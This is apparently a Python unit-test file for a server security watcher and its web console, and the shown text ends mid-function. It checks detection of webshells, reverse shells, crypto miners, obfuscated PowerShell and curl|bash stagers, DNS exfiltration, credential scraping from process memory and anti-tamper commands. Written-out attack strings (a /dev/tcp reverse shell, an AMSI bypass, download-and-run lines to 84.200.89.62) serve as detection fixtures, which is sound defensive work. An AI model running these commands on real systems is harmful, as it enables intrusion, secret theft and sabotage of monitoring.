#!/usr/bin/env python3
"""Unit tests for security_watcher.py (detection, quarantine, auto-kill, FIM)."""

from __future__ import annotations

import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

# Never write unit-test fixtures into the live production Guardian SOC database!
os.environ["SOC_DISABLE_STORE"] = "1"

import security_watcher as sw


class TestSecurityWatcher(unittest.TestCase):
    def test_detect_double_ext_dangerous_ext_polyglot_and_webshell(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)

            # 1. Double extension .php.xlsx
            f1 = tmp / "invoice.php.xlsx"
            f1.write_text("dummy", encoding="utf-8")
            t1 = sw.inspect_file_for_threat(f1)
            self.assertIsNotNone(t1)
            self.assertEqual(t1[0], "DOUBLE-EXTENSION BACKDOOR")

            # 2. Dangerous extension .exe / .bat / .aspx
            for ext in (".exe", ".bat", ".aspx", ".ps1"):
                fx = tmp / f"dropper{ext}"
                fx.write_bytes(b"hello")
                tx = sw.inspect_file_for_threat(fx)
                self.assertIsNotNone(tx, f"Expected threat for {ext}")
                self.assertEqual(tx[0], "EKSTENSI BERBAHAYA")

            # 3. Disguised PHP inside normal .xlsx filename (polyglot)
            f3 = tmp / "report.xlsx"
            f3.write_bytes(b"<?php system($_GET['c']); ?>")
            t3 = sw.inspect_file_for_threat(f3)
            self.assertIsNotNone(t3)
            self.assertIn("PHP DI DOKUMEN", t3[0])

            # 4. Disguised Windows EXE inside .jpg
            f4 = tmp / "avatar.jpg"
            f4.write_bytes(b"MZ\x90\x00\x03\x00\x00\x00fakepe")
            t4 = sw.inspect_file_for_threat(f4)
            self.assertIsNotNone(t4)
            self.assertIn("EXE TERSEMBUNYI", t4[0])

            # 5. PHP webshell signature inside .php
            f5 = tmp / "cache.php"
            f5.write_bytes(b"<?php eval(base64_decode('cGhwaW5mbygpOw==')); ?>")
            t5 = sw.inspect_file_for_threat(f5)
            self.assertIsNotNone(t5)
            self.assertEqual(t5[0], "SIGNATURE WEBSHELL / RCE")

            # 6. Node2Shell pattern inside .js
            f6 = tmp / "route.js"
            f6.write_bytes(b"const cp = require('child_process'); cp.exec(req.query.cmd);")
            t6 = sw.inspect_file_for_threat(f6)
            self.assertIsNotNone(t6)
            self.assertEqual(t6[0], "SIGNATURE WEBSHELL / RCE")

            # 7. Clean normal PHP & clean normal PNG -> None
            clean_php = tmp / "index.php"
            clean_php.write_bytes(b"<?php echo 'Hello World'; ?>")
            self.assertIsNone(sw.inspect_file_for_threat(clean_php))

            clean_png = tmp / "logo.png"
            clean_png.write_bytes(b"\x89PNG\r\n\x1a\nnormalpngdata")
            self.assertIsNone(sw.inspect_file_for_threat(clean_png))

    def test_quarantine_file_reversible_and_chmod_000(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            bad = tmp / "shell.php.xlsx"
            bad.write_bytes(b"<?php eval(base64_decode('abc')); ?>")
            qdir = tmp / "quarantine"

            ok, status, qpath, fsha = sw.quarantine_file(bad, qdir, "test")
            self.assertTrue(ok)
            self.assertIn("AUTO-KARANTINA", status)
            self.assertEqual(len(fsha), 64)
            self.assertFalse(bad.exists())
            qp = Path(qpath)
            self.assertTrue(qp.exists())
            self.assertEqual(qp.stat().st_mode & 0o777, 0o000)
            self.assertTrue((qdir / "manifest.jsonl").is_file())
            # Restore permissions so TemporaryDirectory cleanup succeeds cleanly
            qp.chmod(0o600)

    def test_classify_process_revshell_miner_tmp_and_rce(self) -> None:
        by_pid = {
            "100": {"pid": "100", "ppid": "1", "user": "www-data", "comm": "php-fpm7.4", "args": "php-fpm", "exe": "/usr/sbin/php-fpm"},
        }

        # Reverse shell -> auto_kill=True
        p_rev = {"pid": "201", "ppid": "1", "user": "sysadmin", "comm": "bash", "args": "bash -i >& /dev/tcp/203.0.113.1/4444 0>&1", "exe": "/usr/bin/bash"}
        f_rev = sw.classify_process(p_rev, by_pid)
        self.assertIsNotNone(f_rev)
        self.assertTrue(f_rev["auto_kill"])
        self.assertEqual(f_rev["category"], "REVERSE SHELL / RCE")

        # Crypto miner -> auto_kill=True
        p_min = {"pid": "202", "ppid": "1", "user": "sysadmin", "comm": "kworker", "args": "./xmrig -o stratum+tcp://pool.example:3333", "exe": "/tmp/xmrig"}
        f_min = sw.classify_process(p_min, by_pid)
        self.assertIsNotNone(f_min)
        self.assertTrue(f_min["auto_kill"])
        self.assertEqual(f_min["category"], "CRYPTO-MINER")

        # Illegal binary from /dev/shm -> auto_kill=True
        p_shm = {"pid": "203", "ppid": "1", "user": "sysadmin", "comm": "agent", "args": "/dev/shm/.x", "exe": "/dev/shm/.x"}
        f_shm = sw.classify_process(p_shm, by_pid)
        self.assertIsNotNone(f_shm)
        self.assertTrue(f_shm["auto_kill"])

        # Legitimate remotion helper in /tmp -> None (whitelisted!)
        p_ok = {"pid": "204", "ppid": "1", "user": "sysadmin", "comm": "chrome", "args": "/tmp/remotion-v4/chrome", "exe": "/tmp/remotion-v4/chrome"}
        self.assertIsNone(sw.classify_process(p_ok, by_pid))

        # Web RCE (php-fpm spawning bash) -> alert (auto_kill=False)
        p_rce = {"pid": "205", "ppid": "100", "user": "www-data", "comm": "bash", "args": "bash -c id", "exe": "/usr/bin/bash"}
        f_rce = sw.classify_process(p_rce, by_pid)
        self.assertIsNotNone(f_rce)
        self.assertEqual(f_rce["category"], "WEB RCE (SHELL SPAWN)")
        self.assertFalse(f_rce["auto_kill"])

    def test_fim_detects_modified_authorized_keys(self) -> None:
        cfg = sw.get_sec_config()
        state = {"initialized": True, "fim_hashes": {"ssh_authorized_keys": "aaa", "user_crontab": "bbb"}}
        with (
            mock.patch.object(sw, "snapshot_persistence_hashes", return_value={"ssh_authorized_keys": "zzz", "user_crontab": "bbb"}),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            alerts = sw.check_persistence(cfg, state, dry_run=False)
            self.assertEqual(len(alerts), 1)
            self.assertIn("ssh_authorized_keys (DIMODIFIKASI)", alerts[0])
            self.assertEqual(state["fim_hashes"]["ssh_authorized_keys"], "zzz")

    def test_web_attack_sqli_rce_traversal_parser(self) -> None:
        logs = [
            '198.51.100.88 - - [19/Dec/2026:00:50:01 +0800] "GET /login.php?id=1%27+UNION+SELECT+1,2 HTTP/1.1" 200 512',
            '198.51.100.88 - - [19/Dec/2026:00:50:02 +0800] "POST /api?x=__proto__&c=child_process HTTP/1.1" 403 128',
            '198.51.100.88 - - [19/Dec/2026:00:50:03 +0800] "GET /../../etc/passwd HTTP/1.1" 404 64',
            '100.93.214.27 - - [19/Dec/2026:00:50:04 +0800] "GET /index.php HTTP/1.1" 200 1024',
        ]
        res = sw.analyze_web_log_lines(logs)
        self.assertIn("198.51.100.88", res)
        self.assertNotIn("100.93.214.27", res)
        self.assertEqual(res["198.51.100.88"]["hits"], 3)
        self.assertIn("SQL Injection", res["198.51.100.88"]["categories"])
        self.assertIn("RCE / React2Shell / Node2Shell / Stager", res["198.51.100.88"]["categories"])
        self.assertIn("Path Traversal / LFI", res["198.51.100.88"]["categories"])

    def test_deobfuscation_anti_dropper_and_dns_exfil(self) -> None:
        by_pid: dict = {}

        # 1. Exact obfuscated PowerShell DownloadFile payload from real-world incident
        ps_dl = (
            """/c powershell -NoP -Command "try{ $t='System.Net.' + 'Web' + 'Client'; """
            """$u='ht' + 'tp://84.200.89.62/p/' + 'client_' + 'poly.exe'; """
            """$mn='Down' + 'load' + 'File'; nslookup racestart.elosrce.zmim.cc 84.200.89.62 }" """
        )
        f1 = sw.classify_process(
            {"pid": "501", "ppid": "1", "user": "sysadmin", "comm": "pwsh", "args": ps_dl, "exe": "/usr/bin/pwsh"},
            by_pid,
        )
        self.assertIsNotNone(f1)
        self.assertTrue(f1["auto_kill"])
        self.assertEqual(f1["category"], "DOWNLOAD-EXEC STAGER / DROPPER")

        # 2. Exact obfuscated AMSI bypass payload ('Amsi'+'Utils')
        ps_amsi = """powershell -NoP -Command "$a=[Ref].Assembly.GetType('System.Management.Automation.'+'Amsi'+'Utils')" """
        f2 = sw.classify_process(
            {"pid": "502", "ppid": "1", "user": "sysadmin", "comm": "pwsh", "args": ps_amsi, "exe": "/usr/bin/pwsh"},
            by_pid,
        )
        self.assertIsNotNone(f2)
        self.assertTrue(f2["auto_kill"])

        # 3. Linux curl|bash stager with quote-split obfuscation (c''url + $IFS)
        lin_dl = "c''url${IFS}-fsSL${IFS}http://84.200.89.62/p/x.sh | bash"
        f3 = sw.classify_process(
            {"pid": "503", "ppid": "1", "user": "sysadmin", "comm": "sh", "args": lin_dl, "exe": "/bin/sh"},
            by_pid,
        )
        self.assertIsNotNone(f3)
        self.assertTrue(f3["auto_kill"])
        self.assertEqual(f3["category"], "DOWNLOAD-EXEC STAGER / DROPPER")

        # 4. DNS exfiltration to foreign attacker IP -> auto_kill
        dns_bad = "nslookup racestart.elosrce.zmim.cc 84.200.89.62"
        f4 = sw.classify_process(
            {"pid": "504", "ppid": "1", "user": "sysadmin", "comm": "nslookup", "args": dns_bad, "exe": "/usr/bin/nslookup"},
            by_pid,
        )
        self.assertIsNotNone(f4)
        self.assertTrue(f4["auto_kill"])
        self.assertEqual(f4["category"], "DNS EXFILTRATION / C2 CALLBACK")

        # 5. Normal nslookup against 8.8.8.8 AND uvicorn `--host 0.0.0.0` -> clean (no false positive!)
        dns_ok = "nslookup google.com 8.8.8.8"
        self.assertIsNone(
            sw.classify_process(
                {"pid": "505", "ppid": "1", "user": "sysadmin", "comm": "nslookup", "args": dns_ok, "exe": "/usr/bin/nslookup"},
                by_pid,
            )
        )
        uvicorn_ok = "/usr/local/bin/python /usr/local/bin/uvicorn app.main:app --host 0.0.0.0 --port 9001"
        self.assertIsNone(
            sw.classify_process(
                {"pid": "506", "ppid": "1", "user": "root", "comm": "uvicorn", "args": uvicorn_ok, "exe": "/usr/local/bin/python"},
                by_pid,
            )
        )

        # 6. Obfuscated PowerShell RCE probe + /actuator/heapdump probe in web access log
        web_probe = [
            '84.200.89.62 - - [19/Dec/2026:08:25:00 +0800] "GET /api?cmd=powershell+-NoP+%27Down%27%2B%27load%27%2B%27File%27 HTTP/1.1" 400 120',
            '203.0.113.88 - - [19/Dec/2026:08:26:00 +0800] "GET /actuator/heapdump HTTP/1.1" 404 120',
        ]
        wres = sw.analyze_web_log_lines(web_probe)
        self.assertIn("84.200.89.62", wres)
        self.assertIn("203.0.113.88", wres)
        self.assertIn("RCE / React2Shell / Node2Shell / Stager", wres["84.200.89.62"]["categories"])

        # 7. Process memory dump / /proc/*/environ scraping -> auto_kill
        f_mem = sw.classify_process(
            {"pid": "507", "ppid": "1", "user": "sysadmin", "comm": "strings", "args": "strings /proc/1234/environ", "exe": "/usr/bin/strings"},
            by_pid,
        )
        self.assertIsNotNone(f_mem)
        self.assertTrue(f_mem["auto_kill"])
        f_gcore = sw.classify_process(
            {"pid": "508", "ppid": "1", "user": "sysadmin", "comm": "gcore", "args": "gcore -o /tmp/dump 1234", "exe": "/usr/bin/gcore"},
            by_pid,
        )
        self.assertIsNotNone(f_gcore)
        self.assertTrue(f_gcore["auto_kill"])

    def test_privesc_and_rogue_docker_and_new_port(self) -> None:
        lines = [
            "2026-12-19T00:50:00+08:00 test-server sudo: www-data : user NOT in sudoers ; TTY=pts/0 ; COMMAND=/bin/sh",
            "2026-12-19T00:50:05+08:00 test-server useradd[999]: new user: name=backdoor, UID=1005",
        ]
        evs = sw.analyze_privesc_lines(lines)
        self.assertEqual(len(evs), 2)
        self.assertEqual(evs[0]["type"], "USER NOT IN SUDOERS")
        self.assertEqual(evs[1]["type"], "USER BARU DIBUAT")

        # Rogue malicious Docker container detection -> MUST auto-pause!
        cfg = sw.get_sec_config()
        state = {"initialized": True, "known_containers": {"nginx": "nginx:alpine"}}
        with (
            mock.patch.object(sw, "get_running_containers_map", return_value={"nginx": "nginx:alpine", "evil": "xmrig-miner:latest"}),
            mock.patch.object(sw, "inspect_container_risk", return_value=["image/nama crypto-miner"]),
            mock.patch.object(sw, "pause_docker_container", return_value=(True, "CONTAINER PAUSED (evil) ✅")) as m_pause,
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            alerts = sw.check_docker_rogue(cfg, state, dry_run=False)
            self.assertEqual(len(alerts), 1)
            self.assertIn("evil", alerts[0])
            self.assertIn("OTOMATIS DI-PAUSE", alerts[0])
            m_pause.assert_called_once_with("evil")

        # Outbound C2 socket -> MUST auto-kill!
        c2_state = {"initialized": True, "known_listen_ports": [22, 8080], "alerted_net": {}}
        with (
            mock.patch.object(
                sw,
                "inspect_outbound_c2_sockets",
                return_value=[{"reason": "shell outbound", "local": "10.0.0.1:50000", "remote": "203.0.113.7:4444", "remote_ip": "203.0.113.7", "comm": "bash", "pid": "77777"}],
            ),
            mock.patch.object(sw, "try_kill_process", return_value=(True, "AUTO-KILLED (SIGKILL) ✅", None)) as m_kill,
            mock.patch.object(sw, "get_listening_tcp_ports", return_value=[22, 8080]),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            c2_alerts = sw.check_network_c2(cfg, c2_state, dry_run=False)
            self.assertEqual(len(c2_alerts), 1)
            self.assertIn("AUTO-MITIGATED", c2_alerts[0])
            m_kill.assert_called_once_with("77777")

        # New unexpected listening port detection
        net_state = {"initialized": True, "known_listen_ports": [22, 8080], "alerted_net": {}}
        with (
            mock.patch.object(sw, "inspect_outbound_c2_sockets", return_value=[]),
            mock.patch.object(sw, "get_listening_tcp_ports", return_value=[22, 8080, 4444]),
            mock.patch.object(sw, "get_listening_port_owners", return_value={4444: {"local": "0.0.0.0:4444", "comm": "nc", "pid": "8888", "user": "www-data", "cmdline": "nc -lvnp 4444", "container_name": "php_8_3", "container_ip": "10.0.18.2"}}),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            net_alerts = sw.check_network_c2(cfg, net_state, dry_run=False)
            self.assertEqual(len(net_alerts), 1)
            self.assertIn("4444", net_alerts[0])
            self.assertIn("php_8_3", net_alerts[0])
            self.assertIn("nc -lvnp 4444", net_alerts[0])

    def test_docker_lifecycle_removed_alert_and_ephemeral_resolved(self) -> None:
        cfg = sw.get_sec_config()
        state = {"initialized": True, "known_containers": {"nginx": "nginx:alpine"}, "container_meta": {}, "alerted_containers": {}}

        # Step 1: Ephemeral container appears -> alert includes Docker IP, --rm mode, and cmdline
        with (
            mock.patch.object(sw, "get_running_containers_map", return_value={"nginx": "nginx:alpine", "romantic_northcutt": "php:8.3-fpm"}),
            mock.patch.object(sw, "get_container_details", return_value={"name": "romantic_northcutt", "image": "php:8.3-fpm", "ip": "172.17.0.2", "network": "bridge", "cmd": "php artisan test", "mounts": ["/DATA/AppData/netmon:/app"], "auto_remove": True, "privileged": False}),
            mock.patch.object(sw, "inspect_container_risk", return_value=[]),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            a_new = sw.check_docker_rogue(cfg, state, dry_run=False)
            self.assertEqual(len(a_new), 1)
            self.assertIn("172.17.0.2", a_new[0])
            self.assertIn("php artisan test", a_new[0])
            self.assertIn("--rm", a_new[0])

        # Step 2: Ephemeral container finishes & disappears -> RESOLVED notification sent!
        with (
            mock.patch.object(sw, "get_running_containers_map", return_value={"nginx": "nginx:alpine"}),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            a_rm = sw.check_docker_rogue(cfg, state, dry_run=False)
            self.assertEqual(len(a_rm), 1)
            self.assertIn("RESOLVED · CONTAINER TERHAPUS", a_rm[0])
            self.assertIn("romantic_northcutt", a_rm[0])
            self.assertIn("172.17.0.2", a_rm[0])
            self.assertIn("php artisan test", a_rm[0])
            self.assertNotIn("romantic_northcutt", state["alerted_containers"])

        # Step 3: Baseline production container stops -> WARNING / INFO stop notification sent!
        with (
            mock.patch.object(sw, "get_running_containers_map", return_value={}),
            mock.patch.object(sw.monitor, "send_telegram", return_value=True),
        ):
            a_down = sw.check_docker_rogue(cfg, state, dry_run=False)
            self.assertEqual(len(a_down), 1)
            self.assertIn("CONTAINER BERHENTI", a_down[0])
            self.assertIn("nginx", a_down[0])

    def test_outbound_php_smart_filter_forensics_and_secret_redaction(self) -> None:
        # 1. Secret redaction never leaks tokens/passwords
        redacted = sw.redact_sensitive_cmdline("curl -H 'Authorization: Bearer secret_token_123456' --password=mysecret ghp_abcdefghijklmnopqrstuvwx")
        self.assertNotIn("secret_token_123456", redacted)
        self.assertNotIn("mysecret", redacted)
        self.assertNotIn("ghp_abcdefghijklmnopqrstuvwx", redacted)
        self.assertIn("[REDACTED]", redacted)

        # 2. Legitimate `php composer` to GitHub 20.205.243.168:443 is NOT flagged/killed!
        ss_composer = '0 0 172.17.0.3:45100 20.205.243.168:443 users:(("php",pid=1136851,fd=7))\n'
        with (
            mock.patch.object(sw.monitor, "_run_cmd", return_value=ss_composer),
            mock.patch.object(sw, "collect_pid_forensics", return_value={"pid": "1136851", "ppid": "1", "user": "root", "comm": "php", "cmdline": "php /usr/local/bin/composer install", "exe": "/usr/local/bin/php", "cwd": "/app", "parent_comm": "bash", "container_name": "netmon-build", "container_ip": "172.17.0.3"}),
        ):
            hits = sw.inspect_outbound_c2_sockets()
            self.assertEqual(hits, [])

        # 3. Malicious `php -r fsockopen(...)` to external IP IS caught with auto_kill=True & full forensics!
        ss_evil = '0 0 10.0.18.2:55123 203.0.113.55:443 users:(("php",pid=99911,fd=5))\n'
        with (
            mock.patch.object(sw.monitor, "_run_cmd", return_value=ss_evil),
            mock.patch.object(sw, "collect_pid_forensics", return_value={"pid": "99911", "ppid": "12", "user": "www-data", "comm": "php", "cmdline": "php -r '$s=fsockopen(\"203.0.113.55\",443);'", "exe": "/usr/local/bin/php", "cwd": "/var/www", "parent_comm": "php-fpm", "container_name": "php_8_3", "container_ip": "10.0.18.2"}),
            mock.patch.object(sw, "reverse_dns_hint", return_value="evil.example.invalid"),
        ):
            hits = sw.inspect_outbound_c2_sockets()
            self.assertEqual(len(hits), 1)
            self.assertTrue(hits[0]["auto_kill"])
            self.assertEqual(hits[0]["local"], "10.0.18.2:55123")
            self.assertEqual(hits[0]["container_name"], "php_8_3")
            msg = sw.format_network_c2_alert("mances-pc", hits, [], action_status="AUTO-KILLED (SIGKILL) ✅")
            self.assertIn("10.0.18.2:55123", msg)
            self.assertIn("Docker: php_8_3 (10.0.18.2)", msg)
            self.assertIn("fsockopen", msg)
            self.assertIn("evil.example.invalid", msg)

    def test_pending_alert_queue_prevents_missed_alerts(self) -> None:
        cfg = sw.get_sec_config()
        state: dict = {"pending_alerts": []}

        # First attempt fails -> queued cleanly into state
        with mock.patch.object(sw.monitor, "send_telegram", return_value=False):
            ok = sw.dispatch_alert(cfg, state, "<b>CRITICAL TEST ALERT</b>", dry_run=False)
            self.assertFalse(ok)
            self.assertEqual(len(state["pending_alerts"]), 1)

        # Next cron tick succeeds -> flushed and queue cleared!
        with mock.patch.object(sw.monitor, "send_telegram", return_value=True) as m_send:
            flushed = sw.flush_pending_alerts(cfg, state, dry_run=False)
            self.assertEqual(flushed, 1)
            self.assertEqual(state["pending_alerts"], [])
            m_send.assert_called_once()
            self.assertIn("Terkirim ulang dari antrean", m_send.call_args[0][2])

    def test_anti_tamper_self_defense_detection_and_self_fim(self) -> None:
        # 1. Malware attempting to kill/stop Guardian SOC or wipe crontab -> CRITICAL auto_kill=True
        for bad_cmd in (
            "pkill -f guardian-soc",
            "systemctl --user stop guardian-soc.service",
            "crontab -r",
            "rm -rf /DATA/AppData/server-guardian-monitor",
        ):
            finding = sw.classify_process(
                {"pid": "777", "ppid": "1", "user": "www-data", "comm": "sh", "args": bad_cmd, "exe": "/bin/sh"},
                {},
            )
            self.assertIsNotNone(finding, f"Expected Anti-Tamper trigger for: {bad_cmd}")
            self.assertEqual(finding["category"], "ANTI-TAMPER / SELF-DEFENSE")
            self.assertTrue(finding["auto_kill"])

        # 2. Self-FIM includes Guardian SOC's own core defense scripts
        hashes = sw.snapshot_persistence_hashes()
        for key in ("guardian_security_watcher", "guardian_soc_engine", "guardian_soc_daemon", "guardian_soc_web"):
            self.assertIn(key, hashes)

    def test_soc_web_proxy_hardening_robots_and_account_update(self) -> None:
        import http.client
        import json
        import threading
        import soc_engine
        import soc_web

        with tempfile.TemporaryDirectory() as tmp:
            td = Path(tmp)
            env_file = td / ".env"
            user, _ = soc_web.ensure_auth_in_env(env_file, reset_password="OldStrongPassword1!", set_username="admin_old")
            self.assertEqual(user, "admin_old")

            kv = {}
            for line in env_file.read_text(encoding="utf-8").splitlines():
                if "=" in line:
                    k, v = line.split("=", 1)
                    kv[k.strip()] = v.strip().strip('"')

            store = soc_engine.SocStore(db_path=td / "test.db")
            cfg = {"quarantine_dir": td / "quar", "hostname": "test-host"}
            cfg["quarantine_dir"].mkdir()
            srv = soc_web.GuardianSocServer(
                ("127.0.0.1", 0),
                store,
                cfg,
                None,
                kv["SOC_WEB_USER"],
                kv["SOC_WEB_PASS_HASH"],
                kv["SOC_SESSION_SECRET"],
                env_path=env_file,
            )
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                # 1. /robots.txt returns Disallow: / and X-Robots-Tag
                c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
                c.request("GET", "/robots.txt", headers={"X-Forwarded-Proto": "https", "CF-Connecting-IP": "203.0.113.55"})
                r = c.getresponse()
                body = r.read().decode()
                self.assertEqual(r.status, 200)
                self.assertIn("Disallow: /", body)
                self.assertIn("noindex", r.getheader("X-Robots-Tag", ""))
                self.assertIn("max-age=", r.getheader("Strict-Transport-Security", ""))

                # 2. Login via Cloudflare proxy sets Secure cookie & logs real CF-Connecting-IP
                c.request(
                    "POST",
                    "/api/login",
                    body=json.dumps({"username": "admin_old", "password": "OldStrongPassword1!"}),
                    headers={
                        "Content-Type": "application/json",
                        "X-Forwarded-Proto": "https",
                        "CF-Connecting-IP": "198.51.100.77",
                    },
                )
                r = c.getresponse()
                data = json.loads(r.read().decode())
                cookie_hdr = r.getheader("Set-Cookie", "")
                self.assertEqual(r.status, 200)
                self.assertTrue(data["ok"])
                self.assertIn("Secure", cookie_hdr)
                self.assertIn("HttpOnly", cookie_hdr)
                sid = cookie_hdr.split(";")[0]
                csrf = data["csrf"]
                events = store.list_audit_events(5)
                self.assertEqual(events[0]["target"], "198.51.100.77")

                # 3. Account update rejects wrong current password
                c.request(
                    "POST",
                    "/api/account/update",
                    body=json.dumps({"current_password": "WrongPassword!", "new_username": "salman_new"}),
                    headers={"Content-Type": "application/json", "Cookie": sid, "X-CSRF-Token": csrf},
                )
                r = c.getresponse()
                r.read()
                self.assertEqual(r.status, 403)

                # 4. Account update succeeds with valid current password, rotates session & writes .env
                c.request(
                    "POST",
                    "/api/account/update",
                    body=json.dumps({
                        "current_password": "OldStrongPassword1!",
                        "new_username": "salman_soc",
                        "new_password": "NewVeryStrongPassword2!",
                    }),
                    headers={
                        "Content-Type": "application/json",
                        "Cookie": sid,
                        "X-CSRF-Token": csrf,
                        "X-Forwarded-Proto": "https",
                        "CF-Connecting-IP": "198.51.100.77",
                    },
                )
                r = c.getresponse()
                upd = json.loads(r.read().decode())
                new_cookie = r.getheader("Set-Cookie", "")
                self.assertEqual(r.status, 200)
                self.assertEqual(upd["user"], "salman_soc")
                self.assertIn("Secure", new_cookie)
                self.assertEqual(srv.auth_user, "salman_soc")
                self.assertIn('SOC_WEB_USER="salman_soc"', env_file.read_text(encoding="utf-8"))

                # 5. Old cookie is invalidated after password rotation
                c.request("GET", "/api/overview", headers={"Cookie": sid})
                r = c.getresponse()
                r.read()
                self.assertEqual(r.status, 401)

                # 6. New cookie works cleanly
                c.request("GET", "/api/overview", headers={"Cookie": new_cookie.split(";")[0]})
                r = c.getresponse()
                ov = json.loads(r.read().decode())
                self.assertEqual(r.status, 200)
                self.assertEqual(ov["user"], "salman_soc")
                c.close()
            finally:
                srv.shutdown()
                srv.server_close()

    def test_telegram_soc_footer_uses_public_url(self) -> None:
        import soc_engine

        old = os.environ.get("SOC_PUBLIC_URL")
        try:
            os.environ["SOC_PUBLIC_URL"] = "https://soc.example.com/"
            rec = {"case_id": "CASE-TEST-01", "mitre_id": "T1059", "storyline": {}}
            footer = soc_engine.format_storyline_telegram_footer(rec)
            self.assertIn("https://soc.example.com/#case/CASE-TEST-01", footer)
        finally:
            if old is None:
                os.environ.pop("SOC_PUBLIC_URL", None)
            else:
                os.environ["SOC_PUBLIC_URL"] = old

    def test_soc_ui_account_drawer_and_js_integrity(self) -> None:
        import re
        import shutil
        import subprocess

        ui_path = Path(__file__).resolve().parent / "soc_ui.html"
        html_txt = ui_path.read_text(encoding="utf-8")
        m = re.search(r"<script>(.*)</script>", html_txt, re.S)
        self.assertIsNotNone(m)
        js = m.group(1)
        defined = set(re.findall(r"\b(?:async\s+)?function\s+([A-Za-z0-9_$]+)\s*\(", js))
        self.assertIn("openDrawerShell", defined)
        self.assertIn("openAccountDrawer", defined)
        self.assertIn("saveAccountCredentials", defined)
        self.assertIn("submitCaseTriage", defined)
        self.assertIn("openAddPolicyDrawer", defined)
        self.assertIn("renderPolicies", defined)
        self.assertIn("deletePolicy", defined)
        self.assertIn("mitigateCase", defined)
        self.assertNotIn("openDrawer(", js)
        self.assertNotIn('value="salman"', html_txt)
        self.assertIn("openDrawerShell();", js[js.find("function openAccountDrawer"):])
        if shutil.which("node"):
            with tempfile.NamedTemporaryFile("w", suffix=".js", delete=False) as tf:
                tf.write(js)
                tf_path = tf.name
            try:
                res = subprocess.run(["node", "--check", tf_path], capture_output=True, text=True)
                self.assertEqual(res.returncode, 0, res.stderr)
            finally:
                Path(tf_path).unlink(missing_ok=True)

    def test_inspect_container_risk_no_crash_and_blocklist_image(self) -> None:
        # Regression test: previously crashed with NameError: name 'args' is not defined
        risks_clean = sw.inspect_container_risk("demo-web", "demo-web:latest")
        self.assertIsInstance(risks_clean, list)
        pol = {"BLOCK": {"container_image": [{"id": 1, "value": "evil/miner:latest"}]}, "ALLOW": {}}
        risks_blk = sw.inspect_container_risk("bad-app", "evil/miner:latest", policies=pol)
        self.assertTrue(any("Local Blocklist" in r for r in risks_blk))

    def test_parse_docker_published_ports(self) -> None:
        sample = (
            "demo-web\tdemo-web:latest\t0.0.0.0:8844->8080/tcp, [::]:8844->8080/tcp\n"
            "nginx\tnginx:alpine\t0.0.0.0:80->80/tcp, 0.0.0.0:443->443/tcp\n"
            "dns\tcoredns\t0.0.0.0:5353->53/udp\n"
        )
        pmap = sw.parse_docker_published_ports(sample)
        self.assertIn(8844, pmap)
        self.assertEqual(pmap[8844]["container_name"], "demo-web")
        self.assertEqual(pmap[8844]["image"], "demo-web:latest")
        self.assertIn(80, pmap)
        self.assertNotIn(5353, pmap)

    def test_policy_validation_guardrails_and_matching(self) -> None:
        import soc_engine

        # Anti-self-lockout guardrails for BLOCK
        for bad_ip in ("127.0.0.1", "192.168.1.10", "10.0.0.5", "100.64.0.10"):
            with self.assertRaises(ValueError):
                soc_engine.validate_policy_rule("BLOCK", "ip", bad_ip)
        with self.assertRaises(ValueError):
            soc_engine.validate_policy_rule("BLOCK", "container_image", "postgres:17")
        with self.assertRaises(ValueError):
            soc_engine.validate_policy_rule("BLOCK", "cmdline", "python3 security_watcher.py")
        with self.assertRaises(ValueError):
            soc_engine.validate_policy_rule("BLOCK", "path", "/tmp")

        # Anti-overbroad-allowlist guardrails for ALLOW
        for bad_shell in ("bash", "sh", "curl", "php -r test"):
            with self.assertRaises(ValueError):
                soc_engine.validate_policy_rule("ALLOW", "cmdline", bad_shell)
        with self.assertRaises(ValueError):
            soc_engine.validate_policy_rule("ALLOW", "path", "/var/www")

        # Valid rules + SQLite Threat Intel sync + process/file enforcement
        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            store = soc_engine.SocStore(db_path=td_path / "soc.db")
            good_sha = "a" * 64
            blk_ip = store.add_policy_rule("BLOCK", "ip", "84.200.89.62", case_id="CASE-1", reason="C2 server", created_by="analyst")
            self.assertEqual(blk_ip["mode"], "BLOCK")
            self.assertTrue(store.lookup_ioc("84.200.89.62")["matched"])

            blk_sha = store.add_policy_rule("BLOCK", "sha256", good_sha, reason="Packed ELF malware", created_by="analyst")
            store.add_policy_rule("BLOCK", "cmdline", "/tmp/evil_stager --run", reason="Confirmed dropper", created_by="analyst")
            store.add_policy_rule("ALLOW", "port", "8844", reason="demo-web app", created_by="analyst")

            pol = store.get_policy_index()
            dec_f, reason_f = sw.match_file_policy(Path("/tmp/drop.bin"), good_sha, pol, store=store)
            self.assertEqual(dec_f, "BLOCK")
            self.assertIn("Local Blocklist", reason_f)

            proc = {"pid": "4242", "ppid": "1", "user": "www-data", "comm": "sh", "args": "sh -c /tmp/evil_stager --run", "exe": ""}
            dec_p, finding_p = sw.match_process_policy(proc, {}, pol, store=store)
            self.assertEqual(dec_p, "BLOCK")
            self.assertIsNotNone(finding_p)
            self.assertTrue(finding_p["auto_kill"])

            # Deleting BLOCK IP also removes local_blocklist from Threat Intel
            store.delete_policy_rule(int(blk_ip["id"]))
            self.assertFalse(store.lookup_ioc("84.200.89.62")["matched"])
            self.assertIsNotNone(store.delete_policy_rule(int(blk_sha["id"])))

    def test_soc_web_verdict_triage_and_policies_api(self) -> None:
        import http.client
        import json
        import threading
        import soc_engine
        import soc_web

        with tempfile.TemporaryDirectory() as td:
            td_path = Path(td)
            env_file = td_path / ".env"
            state_file = td_path / "security-state.json"
            user, _ = soc_web.ensure_auth_in_env(env_file, reset_password="StrongPassword123!", set_username="analyst")
            kv = dict(
                line.split("=", 1)
                for line in env_file.read_text(encoding="utf-8").splitlines()
                if "=" in line and not line.startswith("#")
            )
            store = soc_engine.SocStore(db_path=td_path / "soc.db")
            rec = soc_engine.record_incident(
                store,
